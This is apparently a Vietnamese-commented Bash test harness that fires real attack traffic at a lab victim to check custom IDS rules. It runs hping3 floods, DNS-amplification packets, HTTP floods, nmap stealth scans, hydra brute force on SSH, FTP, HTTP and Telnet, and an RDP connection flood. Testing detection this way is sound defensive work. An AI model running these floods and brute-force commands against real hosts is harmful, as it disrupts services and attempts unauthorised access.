#!/usr/bin/env bash
# test_attacks.sh — sinh traffic tấn công THẬT để demo (chạy trên MÁY HACKER .139).
# Phủ toàn bộ rule tự viết. Yêu cầu: Victim đã bật dịch vụ (chạy setup_victim.sh).
# Cần cài: sudo apt-get install -y hping3 nmap hydra apache2-utils
# Dùng:    sudo ./test_attacks.sh <target-ip>   (mặc định: 192.168.189.161)
set -uo pipefail

TARGET="${1:-192.168.189.161}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLIST="$SCRIPT_DIR/wordlists/small.txt"

command -v hping3 >/dev/null || { echo "Thiếu hping3: sudo apt-get install -y hping3"; exit 1; }
command -v nmap   >/dev/null || { echo "Thiếu nmap: sudo apt-get install -y nmap"; exit 1; }
command -v hydra  >/dev/null || { echo "Thiếu hydra: sudo apt-get install -y hydra"; exit 1; }
[ -f "$WORDLIST" ] || { echo "Thiếu wordlist: $WORDLIST"; exit 1; }

# Flood trong 5 giây (KHÔNG dùng -c để chắc chắn vượt ngưỡng detection_filter;
# timeout để tránh treo). hping3 --flood gửi hàng chục nghìn gói/giây.
flood() { timeout 5 sudo hping3 "$@" --flood "$TARGET" || true; }

echo "== Target: $TARGET =="

# --- DDoS / DoS ---
echo "[1/13] DDoS: SYN flood         -> rule 1000001"
flood -S -p 80
echo "[2/13] DDoS: RST flood         -> rule 1000002"
flood -R -p 80
echo "[3/13] DDoS: ICMP flood        -> rule 1000003"
flood --icmp
echo "[4/13] DDoS: UDP flood         -> rule 1000004"
flood --udp -p 53
echo "[5/13] DDoS: DNS amplification -> rule 1000005 (phản hồi DNS lớn >512B, src port 53)"
sudo hping3 --udp -s 53 -k -p 40000 -d 600 -i u10000 -c 100 "$TARGET" 2>/dev/null || true
echo "[6/13] DDoS: HTTP GET flood    -> rule 1000006"
if command -v ab >/dev/null; then
    ab -n 3000 -c 50 "http://$TARGET/" >/dev/null 2>&1 || true
else
    echo "       (không có 'ab': sudo apt-get install -y apache2-utils) — dùng curl vòng lặp"
    for _ in $(seq 400); do curl -s -o /dev/null -m 1 "http://$TARGET/" || true; done
fi

# --- Quét cổng ---
echo "[7/13] Quét cổng: SYN / FIN / XMAS / NULL -> inspector + 1001001/1001003 + XMAS built-in"
sudo nmap -sS -p 1-1024 "$TARGET" || true
sudo nmap -sF -p 1-1024 "$TARGET" || true
sudo nmap -sX -p 1-1024 "$TARGET" || true
sudo nmap -sN -p 1-1024 "$TARGET" || true

# --- Brute force ---
echo "[8/13]  Brute force: SSH    -> rule 1002001/1002002"
sudo hydra -t 4 -l root  -P "$WORDLIST" "ssh://$TARGET" || true

echo "[9/13]  Brute force: FTP    -> rule 1002003 (530 Login incorrect)"
sudo hydra -t 4 -l test  -P "$WORDLIST" "ftp://$TARGET" || true

echo "[10/13] HTTP Basic-Auth 401 -> rule 1002005"
sudo hydra -t 4 -l admin -P "$WORDLIST" "$TARGET" http-get /protected/ || true

echo "[11/13] HTTP login POST     -> rule 1002004"
for _ in $(seq 20); do
    curl -s -o /dev/null -m 2 -d 'user=admin&pass=x' "http://$TARGET/login" || true
done

echo "[12/13] Brute force: Telnet -> rule 1002006 (Login incorrect)"
sudo hydra -t 4 -l test  -P "$WORDLIST" "telnet://$TARGET" || true

echo "[13/13] RDP connection flood -> rule 1002007 (X.224 Connection Request)"
RDP_CR='\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00'
for _ in $(seq 10); do
    printf "$RDP_CR" | timeout 2 bash -c "cat >/dev/tcp/$TARGET/3389" 2>/dev/null || true
done

echo
echo "Xong. Trên IDS kiểm tra từng rule đã báo chưa:"
echo "  curl -s \"http://localhost:9200/ids-alerts-*/_search\" -H 'Content-Type: application/json' -d '"
echo "  {\"size\":0,\"aggs\":{\"theo_sid\":{\"terms\":{\"field\":\"sid\",\"size\":30}}}}' | python3 -m json.tool"
